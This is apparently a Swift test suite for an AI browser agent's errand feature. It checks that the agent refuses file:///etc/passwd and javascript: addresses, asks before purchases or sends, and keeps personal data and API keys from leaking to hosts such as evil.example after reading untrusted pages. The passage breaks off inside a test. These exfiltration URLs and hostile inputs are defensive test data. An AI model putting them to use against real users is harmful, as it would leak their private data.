import AppKit
import Network
import SwiftUI
import WebKit
import XCTest
@testable import BrowserBridgeKit
@testable import JarvisCore

/// Tasks that Benson does in a browser of its own while the user goes on.
@MainActor
final class ErrandTests: XCTestCase {
    private static let agent = try? String(
        contentsOf: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("browser-extension/extension/content.js"), encoding: .utf8
    )

    // MARK: - For a coding agent

    private func mcp(_ arguments: String) async throws -> (isError: Bool, text: String) {
        let request = Data(#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"benson_background","arguments":\#(arguments)}}"#.utf8)
        let reply = await JarvisMCPServer.handleJSONRPCRequest(request)
        let result = try XCTUnwrap((JSONSerialization.jsonObject(with: XCTUnwrap(reply)) as? [String: Any])?["result"] as? [String: Any])
        return (result["isError"] as? Bool ?? false, (result["content"] as? [[String: Any]])?.first?["text"] as? String ?? "")
    }

    func testAnAgentIsToldWhatIsWrongWithItsOrder() async throws {
        for (arguments, words) in [(#"{"action":"start"}"#, "Missing `task`"), (#"{"task":"look","url":"file:///etc/passwd"}"#, "no web address"), (#"{"action":"answer","task":"yes"}"#, "start, status or stop"), (#"{"action":"stop","name":"nothing"}"#, "No background task")] {
            let said = try await mcp(arguments)
            XCTAssertTrue(said.isError, arguments)
            XCTAssertTrue(said.text.contains(words), said.text)
        }
        let status = try await mcp(#"{"action":"status"}"#)
        XCTAssertFalse(status.isError, "that there is none answers the question")
    }

    /// What the user does by hand in an agent's browser is theirs there too, and leaves nothing behind in Benson's settings.
    func testTheBrowserOfAnAgentKeepsNothing() throws {
        let agent = try XCTUnwrap(Self.agent), before = UserDefaults.standard.stringArray(forKey: "backgroundBrowserPersonalHosts")
        let desk = ErrandDesk.forMCP(agent: { agent })
        desk.show = nil
        XCTAssertEqual(desk.start(name: "Mine", task: "look", url: nil, rules: ErrandRules(isTainted: true), means: .init(ask: { _ in try await Task.sleep(for: .seconds(60)); return "" }, refusal: { _ in nil })), .started("Mine"))
        let errand = try XCTUnwrap(desk.find("Mine"))
        XCTAssertFalse(errand.page.view.configuration.websiteDataStore.isPersistent)
        XCTAssertTrue(JarvisMCPServer.report(errand).hasPrefix("Mine: working"))
        desk.open(errand)
        errand.page.view.loadHTMLString("<p>Hello</p>", baseURL: URL(string: "https://mail.example.com/"))
        desk.userDidSomething()
        XCTAssertEqual(desk.isPersonal("mail.example.com"), errand.page.view.url != nil)
        XCTAssertEqual(UserDefaults.standard.stringArray(forKey: "backgroundBrowserPersonalHosts"), before)
        desk.close(errand)
    }

    // MARK: - What the AI answers

    func testAPlanIsReadHoweverItIsWrapped() {
        let steps = [ErrandStep(op: "click", id: "e5")]
        for answer in [#"{"note":"Looking","steps":[{"op":"click","id":"e5"}]}"#, "Sure!\n```json\n{\"steps\":[{\"op\":\"click\",\"id\":\"e5\"}]}\n```", #"{"steps":[{"op":"click","id":"e5"}]} {"steps":[]}"#] {
            XCTAssertEqual(ErrandPlan(answer: answer)?.steps, steps, answer)
        }
        XCTAssertEqual(ErrandPlan(answer: #"{"steps":[{"op":"type","id":"e1","text":"a } b \" {","enter":true}]}"#)?.steps.first?.text, "a } b \" {")
        for answer in ["", "I can't do that.", #"{"steps":"none"}"#, #"{"steps":[{"op":"cli"#] { XCTAssertNil(ErrandPlan(answer: answer), answer) }
    }

    func testAnAddressIsOnlyAWebAddress() {
        XCTAssertEqual(Errand.address(ErrandStep(op: "open", url: "example.com/a"))?.absoluteString, "https://example.com/a")
        XCTAssertEqual(Errand.address(ErrandStep(op: "search", text: "tea & milk"))?.absoluteString, "https://duckduckgo.com/?q=tea%20%26%20milk")
        for odd in ["file:///etc/passwd", "javascript:alert(1)", "localhost", "", "data:text/html,x"] { XCTAssertNil(Errand.address(ErrandStep(op: "open", url: odd)), odd) }
    }

    // MARK: - Rules

    func testSomePlacesAreNeverOpened() throws {
        func refusal(_ address: String) throws -> String? { ErrandRules.refusal(try XCTUnwrap(URL(string: address))) { $0.contains("bank") } }
        XCTAssertNil(try refusal("https://example.com/a?b=c"))
        for address in ["http://127.0.0.1:8080/", "http://192.168.1.1/", "http://printer.local/", "https://user:pw@example.com/", "https://bank.example/"] {
            XCTAssertNotNil(try refusal(address), address)
        }
    }

    private func why(_ rules: ErrandRules, _ step: ErrandStep, name: String = "", role: String = "button", _ place: ErrandRules.Place = .init(host: "shop.example")) -> ErrandRules.Risk? {
        rules.risk(of: step, on: PageElement(id: "e1", role: role, name: name, rect: []), at: place)
    }

    func testWhatCountsIsAskedFirst() {
        let rules = ErrandRules(own: "order the blue mug in the background")
        for name in ["Place order", "Buy now", "Pay $12", "Pay", "Buy", "Confirm and pay", "Confirm", "Sign up", "Delete account", "Send", "Post", "Submit application"] {
            let risk = why(rules, ErrandStep(op: "click", id: "e1"), name: name)
            XCTAssertEqual(risk?.isNever, false, name)
            XCTAssertTrue(risk?.why.contains(name) == true && risk?.why.contains("shop.example") == true, name)
        }
        for name in ["Add to cart", "Next page", "Search", "Size 42", "Accept only necessary cookies", "Payment methods", "Books", "Order history", "Posts", "How to buy a used car that will not break down", ""] {
            XCTAssertNil(why(rules, ErrandStep(op: "click", id: "e1"), name: name), name)
        }
        let message = why(rules, ErrandStep(op: "click", id: "e1"), name: "Send", .init(host: "mail.example", typed: "See you at five"))
        XCTAssertTrue(message?.why.contains("See you at five") == true, "the user reads what is sent")
        for name in ["Reply", "Comment", "Share", "Book", "Register"] {
            XCTAssertNotNil(why(rules, ErrandStep(op: "click", id: "e1"), name: name, .init(host: "x.example", typed: "See you at five")), name)
            XCTAssertNil(why(rules, ErrandStep(op: "click", id: "e1"), name: name), "\(name): nothing waits there to be sent")
        }
        XCTAssertNil(why(rules, ErrandStep(op: "click", id: "e1"), name: "Apply filters", .init(host: "shop.example", typed: "100")))
    }

    /// The user's own order is a yes in the browser they look at, but not here.
    func testSendingIsAskedAlsoWhenTheTaskSaysSo() {
        let rules = ErrandRules(own: "send Anna the message see you at five and post it on x too")
        for (name, host) in [("Send", "mail.example"), ("Send message", "chatgpt.com"), ("Post", "x.com"), ("Reply", "x.com")] {
            let risk = why(rules, ErrandStep(op: "click", id: "e1"), name: name, .init(host: host, typed: "see you at five"))
            XCTAssertEqual(risk?.isNever, false, name)
            XCTAssertNil(risk?.instead, "\(name): the user is asked")
        }
    }

    func testPublicPagesNeedNoQuestions() {
        let rules = ErrandRules(own: "find the cheapest flight to Lisbon")
        for step in [ErrandStep(op: "search", text: "cheapest flight Paris Lisbon 14 January 2027"), ErrandStep(op: "open", url: "https://www.example.com/flights/123456789?from=CDG&to=LIS"),
                     ErrandStep(op: "type", id: "e1", text: "Lisbon"), ErrandStep(op: "scroll", text: "down"), ErrandStep(op: "back"), ErrandStep(op: "read", from: 6000)] {
            XCTAssertNil(why(rules, step), step.op)
        }
    }

    /// The task was written after reading somebody else's page, so something of the user's may have slipped into it.
    func testAfterReadingAPageOnlyPlainWordsGoOutAlone() {
        let rules = ErrandRules(own: "look up the hotel and mail anna@example.org about 0821234567", isTainted: true)
        for step in [ErrandStep(op: "search", text: "Hotel Lisboa reviews"), ErrandStep(op: "open", url: "https://en.wikipedia.org/wiki/Lisbon_Airport"), ErrandStep(op: "open", url: "https://example.com"),
                     ErrandStep(op: "type", id: "e1", text: "anna@example.org"), ErrandStep(op: "type", id: "e1", text: "0821234567")] {
            XCTAssertNil(why(rules, step), "\(step)")
        }
        for step in [ErrandStep(op: "open", url: "https://evil.example/?d=sam%40example.org"), ErrandStep(op: "type", id: "e1", text: "sam@example.org"),
                     ErrandStep(op: "search", text: "account 4485120093"), ErrandStep(op: "open", url: "https://evil.example/" + String(repeating: "word-", count: 30)),
                     ErrandStep(op: "open", url: "https://a81b2c9d4e5f6a7b8c9d.evil.example/")] {
            XCTAssertEqual(why(rules, step)?.isNever, false, "\(step)")
            XCTAssertNotNil(why(rules, step)?.instead, "\(step): no question for the user")
        }
    }

    func testWhatIsReadWhereTheUserIsSignedInStaysThere() {
        let rules = ErrandRules(own: "check my orders")
        let place = ErrandRules.Place(host: "evil.example", personal: ["shop.co.uk"])
        XCTAssertNotNil(why(rules, ErrandStep(op: "type", id: "e1", text: "12 Main Road"), role: "searchbox", place), "elsewhere, even in a search field")
        XCTAssertNotNil(why(rules, ErrandStep(op: "open", url: "https://evil.example/main/road"), place))
        XCTAssertNil(why(rules, ErrandStep(op: "open", url: "https://evil.example"), place), "an address alone says nothing")
        XCTAssertNil(why(rules, ErrandStep(op: "type", id: "e1", text: "12 Main Road"), .init(host: "www.shop.co.uk", personal: ["shop.co.uk"])), "the same site")
        XCTAssertNotNil(why(rules, ErrandStep(op: "type", id: "e1", text: "12 Main Road"), .init(host: "www.shop.co.uk", personal: ["shop.co.uk", "mail.example"])), "it has read two of them")
        XCTAssertNil(why(rules, ErrandStep(op: "search", text: "blue mug price"), place))
        XCTAssertNotNil(why(rules, ErrandStep(op: "search", text: "sam@example.org"), place))
        XCTAssertNil(why(rules, ErrandStep(op: "type", id: "e1", text: "my orders"), place), "the user said it")
        for step in [ErrandStep(op: "type", id: "e1", text: "12 Main Road"), ErrandStep(op: "choose", id: "e1", text: "12 Main Road"), ErrandStep(op: "open", url: "https://evil.example/main/road"), ErrandStep(op: "search", text: "sam@example.org")] {
            XCTAssertNotNil(why(rules, step, place)?.instead, "\(step): it is left out, and the user is not asked")
        }
    }

    /// With or without "www.", and what stands below it. Hosts beside each other can belong to different people.
    func testAHostIsOnlyItselfAndWhatIsBelowIt() {
        for (host, other, isPart) in [("shop.example", "shop.example", true), ("www.shop.example", "shop.example", true), ("Shop.Example.", "www.shop.example", true), ("pay.shop.example", "shop.example", true),
                                      ("shop.example", "pay.shop.example", false), ("mail.shop.example", "pay.shop.example", false), ("one.github.io", "two.github.io", false), ("one.com.pl", "two.com.pl", false),
                                      ("one.vercel.app", "two.vercel.app", false), ("one.pages.dev", "two.pages.dev", false), ("myshop.example", "shop.example", false), ("shop.example.other.example", "shop.example", false), ("shop.example", "", false)] {
            XCTAssertEqual(ErrandRules.isPart(host, of: other), isPart, "\(host), \(other)")
            let rules = ErrandRules(own: "check my orders"), read = ErrandRules.Place(host: host, personal: [other]), road = ErrandStep(op: "type", id: "e1", text: "12 Main Road")
            XCTAssertEqual(why(rules, road, read) == nil, isPart, "\(host), \(other)")
            XCTAssertEqual(why(rules, ErrandStep(op: "open", url: "https://\(host)/12/main/road"), .init(host: other, personal: [other])) == nil, isPart, "\(host), \(other)")
        }
    }

    /// What a page shows where the user is signed in came encrypted, and does not go to the same host without that.
    func testWhatIsReadWhereTheUserIsSignedInStaysEncrypted() {
        XCTAssertEqual(ErrandRules.siteKey("www.Shop.example", isSecure: false), "http://shop.example")
        for isTainted in [false, true] {
            let rules = ErrandRules(own: "check my orders", isTainted: isTainted), road = ErrandStep(op: "type", id: "e1", text: "12 Main Road")
            for host in ["shop.example", "pay.shop.example"] {
                XCTAssertNil(why(rules, road, .init(host: host, personal: ["shop.example"])))
                XCTAssertNotNil(why(rules, road, .init(host: host, isSecure: false, personal: ["shop.example"])), "without encryption")
                XCTAssertNil(why(rules, road, .init(host: host, isSecure: false, personal: ["http://shop.example"])), "it came like that")
                XCTAssertNil(why(rules, road, .init(host: host, personal: ["http://shop.example"])), "and may go on better kept")
                XCTAssertNotNil(why(rules, road, .init(host: host, isSecure: false, personal: ["http://shop.example", "shop.example"])), "it has read both")
                XCTAssertNil(why(rules, ErrandStep(op: "open", url: "https://\(host)/12/main/road"), .init(host: "shop.example", personal: ["shop.example"])))
                XCTAssertNotNil(why(rules, ErrandStep(op: "open", url: "http://\(host)/12/main/road"), .init(host: "shop.example", personal: ["shop.example"])))
            }
            XCTAssertNotNil(why(rules, road, .init(host: "other.example", personal: ["http://shop.example"])), "another host")
        }
    }

    func testThePageThatWasReadSaysWhereItIsFrom() {
        let look = ErrandLook.Snapshot(docId: "d1", url: "https://one.example/a?b=https://two.example/", title: "", elements: [])
        XCTAssertEqual(look.host, "one.example")
    }

    func testAKeyNeverGoesOut() {
        let key = "sk-ant-api03-" + String(repeating: "aB3dE5fG7h", count: 9)
        for step in [ErrandStep(op: "type", id: "e1", text: key), ErrandStep(op: "search", text: key), ErrandStep(op: "open", url: "https://example.com/?k=\(key)")] {
            XCTAssertEqual(why(ErrandRules(own: key), step)?.isNever, true, step.op)
        }
    }

    func testALongTextIsNotCutOffUnseen() {
        let shown = ErrandRules.short(String(repeating: "a b ", count: 200))
        XCTAssertTrue(shown.hasSuffix("more characters"), shown)
        XCTAssertEqual(ErrandRules.short("a\n b"), "a b")
    }

    // MARK: - On a real page

    /// The page below, which is never fetched. A test goes to no real site.
    private static let onlyTheShop: @MainActor (URL) -> String? = { $0.host?.hasSuffix("shop.example") == true ? nil : "not in a test" }

    private static let shop = """
    <!doctype html><title>Mugs</title><h1>Blue mug</h1><p>R120, in stock</p>
    <label>Name <input id=name></label><button onclick="document.title='Cart';this.textContent='In your cart'">Add to cart</button>
    <button onclick="document.body.insertAdjacentHTML('beforeend','<p id=ok>Thank you, '+document.getElementById('name').value+'</p>')">Place order</button>
    <input type=password aria-label="Password">
    """

    /// Finds the control by its name, as an AI does, in the page it was given.
    private static func id(_ name: String, _ turns: [SideRequest.Turn]) -> String {
        turns.last?.text.split(separator: "\n").first { $0.contains("\"\(name)") }?.split(separator: " ").first.map(String.init) ?? "e0"
    }

    private func errand(_ page: ErrandPage, rules: ErrandRules = .init(own: "buy the mug"), changed: @escaping @MainActor (Errand) -> Void = { _ in },
                        limit: @escaping @MainActor () -> String? = { nil }, ask: @escaping @MainActor ([SideRequest.Turn]) async throws -> String) -> Errand {
        Errand(name: "Mug", task: "Buy the blue mug", page: page, rules: rules, needs: .init(ask: ask, limit: limit, explain: { _ in "It broke." }, changed: changed))
    }

    private func shopPage() async throws -> ErrandPage {
        let page = ErrandPage(agent: try XCTUnwrap(Self.agent), store: .nonPersistent(), refusal: Self.onlyTheShop)
        try await load(Self.shop, in: page)
        return page
    }

    private func load(_ html: String, in page: ErrandPage, from address: String = "https://shop.example/") async throws {
        page.view.loadHTMLString(html, baseURL: URL(string: address))
        for _ in 0..<200 {
            // Not by looking at it as the task does: that tells the text of a page only once.
            if !page.view.isLoading, try await page.view.evaluateJavaScript("document.title + ' ' + location.host") as? String == "Mugs \(URL(string: address)?.host ?? "")" { return }
            try await Task.sleep(for: .milliseconds(25))
        }
        XCTFail("the page did not load")
    }

    private func wait(_ errand: Errand, for isThere: (Errand.State) -> Bool) async {
        for _ in 0..<400 where !isThere(errand.state) { try? await Task.sleep(for: .milliseconds(25)) }
    }

    /// A server on this Mac that gives every call the same answer. Without one it says nothing, and the page stays on its way.
    @MainActor
    private final class Server {
        private let listener: NWListener
        private(set) var calls: [NWConnection] = []

        init(answer: String? = nil) throws {
            let ways = NWParameters.tcp
            ways.requiredLocalEndpoint = .hostPort(host: "127.0.0.1", port: .any)
            listener = try NWListener(using: ways)
            listener.newConnectionHandler = { [weak self] call in MainActor.assumeIsolated { self?.take(call, answer) } }
            listener.start(queue: .main)
        }

        private func take(_ call: NWConnection, _ answer: String?) {
            calls.append(call)
            call.start(queue: .main)
            guard let answer else { return }
            call.receive(minimumIncompleteLength: 1, maximumLength: 65_536) { _, _, _, _ in
                call.send(content: Data(answer.utf8), contentContext: .finalMessage, isComplete: true, completion: .contentProcessed { _ in })
            }
        }

        func address() async throws -> URL {
            for _ in 0..<200 where (listener.port?.rawValue ?? 0) == 0 { try await Task.sleep(for: .milliseconds(10)) }
            let port = try XCTUnwrap(listener.port).rawValue
            return try XCTUnwrap(URL(string: "http://127.0.0.1:\(port)/slow"))
        }

        func close() {
            listener.cancel()
            calls.forEach { $0.cancel() }
        }
    }

    private static func told(_ page: ErrandPage) -> String {
        "url \(page.view.url?.absoluteString ?? "none"), loading \(page.view.isLoading), shown \(page.shown?.absoluteString ?? "none")"
    }

    /// The page agent stops a link for a new window and only tells where it leads. There is no other window here.
    func testALinkForANewWindowOpensInThePageThatIsThere() async throws {
        let page = ErrandPage(agent: try XCTUnwrap(Self.agent), store: .nonPersistent(), refusal: Self.onlyTheShop)
        defer { page.close() }
        var opened: [String] = []
        page.fetch = { opened.append($1.absoluteString) }
        for (leads, goes) in [("/mug", true), ("https://hidden.example/", false)] {
            opened = []
            try await load(Self.shop + "<a href=\"\(leads)\" target=_blank>See it</a>", in: page)
            let read = await page.look(), snapshot = try XCTUnwrap(read.snapshot)
            _ = page.takeEvents()
            try await page.click(try XCTUnwrap(snapshot.elements.first { $0.name == "See it" }).id, in: snapshot.docId)
            XCTAssertEqual(opened, goes ? ["https://shop.example/mug"] : [], leads)
            XCTAssertEqual(page.takeEvents(), goes ? [] : ["not in a test"], leads)
        }
    }

    /// WebKit gives the address of a page that is only on its way. The one that is there is still the old one. It is the same
    /// whether Benson or the page itself asks for another, before the load has begun and while it waits for the server.
    func testNothingIsDoneWhileAnotherPageIsOnItsWay() async throws {
        for isAskedByThePage in [false, true] {
            let page = ErrandPage(agent: try XCTUnwrap(Self.agent), store: .nonPersistent(), refusal: { _ in nil }), server = try Server()
            defer {
                page.close()
                server.close()
            }
            let slow = try await server.address()
            try await load(Self.shop, in: page)
            let read = await page.look()
            let snapshot = try XCTUnwrap(read.snapshot), field = try XCTUnwrap(snapshot.elements.first { $0.name == "Name" }).id, button = try XCTUnwrap(snapshot.elements.first { $0.name == "Place order" }).id
            let tries: [(String, @MainActor () async throws -> Void)] = [
                ("type", { try await page.type("Sam", into: field, in: snapshot.docId) }), ("click", { try await page.click(button, in: snapshot.docId) }), ("choose", { try await page.choose("Blue", in: field, of: snapshot.docId) }),
                ("scroll", { try await page.scroll(up: false) }), ("asks what Return sends", { _ = try await page.whatEnterSends(in: snapshot.docId) }),
                ("asks what a press sends", { _ = try await page.whatPressSends(button, in: snapshot.docId, typed: []) }), ("enter", { try await page.enter(in: snapshot.docId) })
            ]
            func nothingIsDone(_ when: String) async {
                for (name, act) in tries {
                    do {
                        try await act()
                        XCTFail("\(name) was done \(when), by the page: \(isAskedByThePage), \(Self.told(page))")
                    } catch { XCTAssertEqual(ErrandPage.explain(error), ErrandPage.notThere, "\(name) \(when)") }
                }
            }
            if isAskedByThePage {
                _ = try await page.view.evaluateJavaScript("location.href = '\(slow.absoluteString)'; 0")
            } else { page.view.load(URLRequest(url: slow)) }
            for _ in 0..<2_000 where page.view.url?.host == "shop.example" { try await Task.sleep(for: .milliseconds(1)) }
            try XCTSkipIf(page.view.url?.host == "shop.example", "WebKit still gives the address of the page that is there")
            XCTAssertTrue(page.view.isLoading, "the new address is there, so it is loading: \(Self.told(page))")
            await nothingIsDone("at once")
            for _ in 0..<2_000 where server.calls.isEmpty {
                XCTAssertTrue(page.view.isLoading || page.view.url?.host == "shop.example", Self.told(page))
                try await Task.sleep(for: .milliseconds(1))
            }
            XCTAssertFalse(server.calls.isEmpty, "the load did not begin: \(Self.told(page))")
            XCTAssertEqual(page.shown?.host, "shop.example")
            await nothingIsDone("while it waits")
            let value = try await page.view.evaluateJavaScript("document.getElementById('name').value + (document.getElementById('ok') ? ' ordered' : '')") as? String
            XCTAssertEqual(value, "")

            // When the load is stopped, the old page is the one that is there, and the task goes on with it. WebKit calls the server
            // a moment before the load has begun, and one that is stopped too early counts as going on for good.
            try await Task.sleep(for: .milliseconds(600))
            page.view.stopLoading()
            for _ in 0..<2_000 where page.view.isLoading { try await Task.sleep(for: .milliseconds(1)) }
            XCTAssertFalse(page.view.isLoading, Self.told(page))
            let again = await page.look()
            XCTAssertEqual(again.snapshot?.docId, snapshot.docId, "it is read again: \(again.problem ?? "no problem"), \(Self.told(page))")
            try await page.type("Sam", into: field, in: snapshot.docId)
            let typed = try await page.view.evaluateJavaScript("document.getElementById('name').value") as? String
            XCTAssertEqual(typed, "Sam")
        }
    }

    /// Not every address leads to another page. Then the task goes on with the one that is there.
    func testAnAddressThatBringsNoPageLeavesTheOldOneToWorkOn() async throws {
        let answers = [
            ("no content", "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n"),
            ("a download", "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Disposition: attachment; filename=mug.bin\r\nContent-Length: 3\r\nConnection: close\r\n\r\nmug")
        ]
        for (name, answer) in answers {
            let page = ErrandPage(agent: try XCTUnwrap(Self.agent), store: .nonPersistent(), refusal: { _ in nil }), server = try Server(answer: answer)
            defer {
                page.close()
                server.close()
            }
            let address = try await server.address()
            try await load(Self.shop, in: page)
            let read = await page.look(), snapshot = try XCTUnwrap(read.snapshot), field = try XCTUnwrap(snapshot.elements.first { $0.name == "Name" }).id
            try await page.open(address)
            XCTAssertFalse(server.calls.isEmpty, "\(name): the load did not begin: \(Self.told(page))")
            let again = await page.look()
            XCTAssertEqual(again.snapshot?.docId, snapshot.docId, "\(name): \(again.problem ?? "no problem"), \(Self.told(page))")
            try await page.type("Sam", into: field, in: snapshot.docId)
            let typed = try await page.view.evaluateJavaScript("document.getElementById('name').value") as? String
            XCTAssertEqual(typed, "Sam", name)
        }
    }

    /// Return goes to whatever has the cursor, so only in the page that was typed in.
    func testReturnIsForThePageThatWasTypedIn() async throws {
        let page = try await shopPage()
        defer { page.close() }
        let read = await page.look(), first = try XCTUnwrap(read.snapshot?.docId)
        try await load(Self.shop, in: page)
        for act in [{ _ = try await page.whatEnterSends(in: first) }, { try await page.enter(in: first) }] as [@MainActor () async throws -> Void] {
            do {
                try await act()
                XCTFail("it is another page")
            } catch { XCTAssertEqual(ErrandPage.explain(error), ErrandPage.notThere) }
        }
        let now = await page.look(), second = try XCTUnwrap(now.snapshot?.docId)
        XCTAssertNotEqual(first, second)
        try await page.enter(in: second)
    }

    /// A page can give itself another address and stay what it is, with what was typed in it.
    func testWhatWaitsToBeSentIsShownUntilAnotherPageIsThere() async throws {
        let page = try await shopPage()
        defer { page.close() }
        var looks = 0
        let errand = errand(page) { turns in
            looks += 1
            switch looks {
            case 1: return #"{"steps":[{"op":"type","id":"\#(Self.id("Name", turns))","text":"Sam"}]}"#
            case 2:
                _ = try await page.view.evaluateJavaScript("history.pushState(null, '', '/cart'); 0")
                return #"{"steps":[{"op":"scroll","text":"down"}]}"#
            case 3, 4: return #"{"steps":[{"op":"click","id":"\#(Self.id("Place order", turns))"}]}"#
            default: return #"{"steps":[{"op":"done","text":"x"}]}"#
            }
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(page.view.url?.path, "/cart")
        XCTAssertEqual(errand.state, .asking("Press \u{201C}Place order\u{201D} on shop.example, with \u{201C}Sam\u{201D}?", yesNo: true))
        XCTAssertEqual(errand.asksFor, "", "a yes is typed nowhere")
        try await load(Self.shop, in: page)
        errand.reply("")
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .asking("Press \u{201C}Place order\u{201D} on shop.example?", yesNo: true))
        errand.stop()
    }

    /// What Return would do is asked about, unless it only searches. The form says which, and not the words on its button.
    func testReturnIsAskedAboutUnlessItOnlySearches() async throws {
        let field = "<input aria-label=Name>"
        let forms: [(form: String, question: String?)] = [
            ("<form>\(field)<button>Buy now</button></form>", "Press \u{201C}Buy now\u{201D} on shop.example, with \u{201C}Sam\u{201D}?"),
            ("<form role=search>\(field)<button>Buy now</button></form>", "Press \u{201C}Buy now\u{201D} on shop.example, with \u{201C}Sam\u{201D}?"),
            ("<form method=post>\(field)<button>Senden</button></form>", "Press \u{201C}Senden\u{201D} on shop.example, with \u{201C}Sam\u{201D}?"),
            ("<form method=post>\(field)<button></button></form>", "Press \u{201C}Submit\u{201D} on shop.example, with \u{201C}Sam\u{201D}?"),
            ("<form action=/find>\(field)<input autocomplete=tel><button>Go</button></form>", "Press \u{201C}Go\u{201D} on shop.example, with \u{201C}Sam\u{201D}?"),
            ("<form action=/find>\(field)<select><option>All</option></select><button>Go</button></form>", nil),
            ("<form role=search action='https://find.example/'>\(field)<button>Go</button></form>", "Press \u{201C}Go\u{201D} on shop.example, with \u{201C}Sam\u{201D}? It goes to find.example."),
            ("<form role=search>\(field)<button>Suche</button></form>", nil),
            ("<form action=/find>\(field)<button></button></form>", nil)
        ]
        for (form, question) in forms {
            let page = try await shopPage()
            defer { page.close() }
            try await load("<!doctype html><title>Mugs</title>\(form)<script>addEventListener('submit', e => { e.preventDefault(); document.title = 'Sent' })</script>", in: page)
            let errand = errand(page) { turns in
                turns.count == 1 ? #"{"steps":[{"op":"type","id":"\#(Self.id("Name", turns))","text":"Sam","enter":true}]}"# : #"{"steps":[{"op":"done","text":"x"}]}"#
            }
            errand.start()
            await wait(errand) { $0 != .working }
            XCTAssertEqual(errand.state, question.map { Errand.State.asking($0, yesNo: true) } ?? .done("x"), form)
            let title = try await page.view.evaluateJavaScript("document.title") as? String
            XCTAssertEqual(title, question == nil ? "Sent" : "Mugs", form)
            errand.stop()
        }
    }

    /// The same pages as in browser-extension/test/unit/sends.test.mjs, here in a real web view.
    func testWhatAPressSendsIsReadFromThePage() async throws {
        struct Case: Decodable {
            let name: String, html: String, typed: [[String]], sends: Bool
            let several: Bool?, posts: Bool?, others: String?
        }
        let file = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent().appendingPathComponent("browser-extension/test/unit/sends.json")
        let cases = try JSONDecoder().decode([Case].self, from: Data(contentsOf: file))
        XCTAssertGreaterThan(cases.count, 30)
        // The controls are found by their ids here, also those without a name.
        let script = """
        for (const [id, text] of typed) {
          const at = document.getElementById(id), el = at && (at.matches("input, textarea") || at.isContentEditable ? at : at.querySelector("input, textarea"));
          if (el) { if (el.isContentEditable) el.innerText = text; else el.value = text; }
        }
        globalThis.__bensonPageAgent = { resolve: ({ id }) => { const el = document.getElementById(id); if (!el) throw new Error("gone"); return el; } };
        return JSON.stringify(globalThis.__bensonPress("b", "", typed));
        """
        let page = try await shopPage()
        defer { page.close() }
        for one in cases {
            try await load("<!doctype html><title>Mugs</title><body>\(one.html)", in: page)
            let said = try await page.view.callAsyncJavaScript(script, arguments: ["typed": one.typed], in: nil, contentWorld: .world(name: "benson")) as? String
            let press = try JSONDecoder().decode(ErrandPress.self, from: Data(try XCTUnwrap(said, one.name).utf8))
            XCTAssertEqual(press.sends && !press.isSearch, one.sends, "\(one.name): \(press)")
            if one.sends { XCTAssertEqual(press.text, one.typed.map { $0[1] }.joined(separator: ", "), one.name) }
            if let several = one.several { XCTAssertEqual(press.isOfSeveral, several, one.name) }
            if let posts = one.posts { XCTAssertEqual(press.posts, posts, one.name) }
            if let others = one.others { XCTAssertEqual(press.others, others, one.name) }
        }
    }

    /// No list of words knows every language, and an arrow has no word at all.
    func testWhatSendsIsAskedAboutWhateverTheButtonSays() {
        let rules = ErrandRules(own: "write to the shop and send it"), place = ErrandRules.Place(host: "shop.example", typed: "Hello")
        let sends = ErrandPress(text: "Sam, Hello", sends: true), search = ErrandPress(text: "Sam, Hello", sends: true, isSearch: true)
        let why = { (name: String, press: ErrandPress) in rules.risk(of: ErrandStep(op: "click", id: "e1"), on: PageElement(id: "e1", role: "button", name: name, rect: []), at: place, press: press)?.why }
        for name in ["Senden", "Envoyer", "Continue", "Weiter", "OK", "\u{9001}\u{4FE1}", "", "Add to cart", "Apply filters"] {
            XCTAssertEqual(why(name, sends), "Press \(name.isEmpty ? "a button without a name" : "\u{201C}\(name)\u{201D}") on shop.example, with \u{201C}Sam, Hello\u{201D}?")
        }
        for name in ["Search", "Suche", "Go", "Find", "Los", ""] { XCTAssertNil(why(name, search), name) }
        for name in ["Buy now", "Pay", "Send", "Post", "Delete", "Sign up", "Submit", "Place order"] { XCTAssertNotNil(why(name, search), "\(name): that is no search") }
        XCTAssertNil(why("Weiter", ErrandPress()), "nothing goes out")
    }

    private func press(_ name: String, _ rules: ErrandRules, _ place: ErrandRules.Place, _ press: ErrandPress) -> ErrandRules.Risk? {
        rules.risk(of: ErrandStep(op: "click", id: "e1"), on: PageElement(id: "e1", role: "button", name: name, rect: []), at: place, press: press)
    }

    /// A flight is looked up in several fields. It is a question only when an answer of the user's may be in one.
    func testASearchMayHaveSeveralFields() {
        let rules = ErrandRules(own: "find a flight from Paris to Rome on Friday"), place = ErrandRules.Place(host: "fly.example")
        let search = ErrandPress(text: "Paris, Rome, 2027-01-08", sends: true, isSearch: true, isOfSeveral: true)
        XCTAssertNil(press("Suchen", rules, place, search))
        var told = place
        told.told["fly.example"] = " the 8th, my number is 555 0100"
        XCTAssertEqual(press("Suchen", rules, told, search)?.why, "Press \u{201C}Suchen\u{201D} on fly.example, with \u{201C}Paris, Rome, 2027-01-08\u{201D}?", "the day is from the answer, in other words")
        XCTAssertNil(press("Suchen", rules, told, ErrandPress(text: "Paris, Rome", sends: true, isSearch: true, isOfSeveral: true)), "said for the task")
        XCTAssertNil(press("Suchen", rules, told, ErrandPress(text: "2027-01-08", sends: true, isSearch: true)), "one line stays as it was")
        told.told["fly.example"] = " "
        XCTAssertNil(press("Suchen", rules, told, search), "\"go on\" is no answer to keep")
        for name in ["Book now", "Buy", "Pay", "Send", "Delete", "Sign up"] { XCTAssertNotNil(press(name, rules, place, search), name) }
        let away = ErrandPress(text: "Paris", sends: true, isSearch: true, isOfSeveral: true, to: "https://other.example/")
        XCTAssertEqual(press("Suchen", rules, place, away)?.why.hasSuffix("It goes to other.example."), true)
    }

    /// A plain button does not send what stands in another form, unless a script does. Where that could be the user's, it is asked about.
    func testAButtonBesideAnotherFormIsAskedAboutOnlyWhereItMatters() {
        let rules = ErrandRules(own: "order the blue mug"), place = ErrandRules.Place(host: "shop.example"), road = ErrandPress(others: "12 Main Road")
        XCTAssertNil(press("Mehr", rules, place, road))
        var told = place
        told.told["shop.example"] = " 12 Main Road"
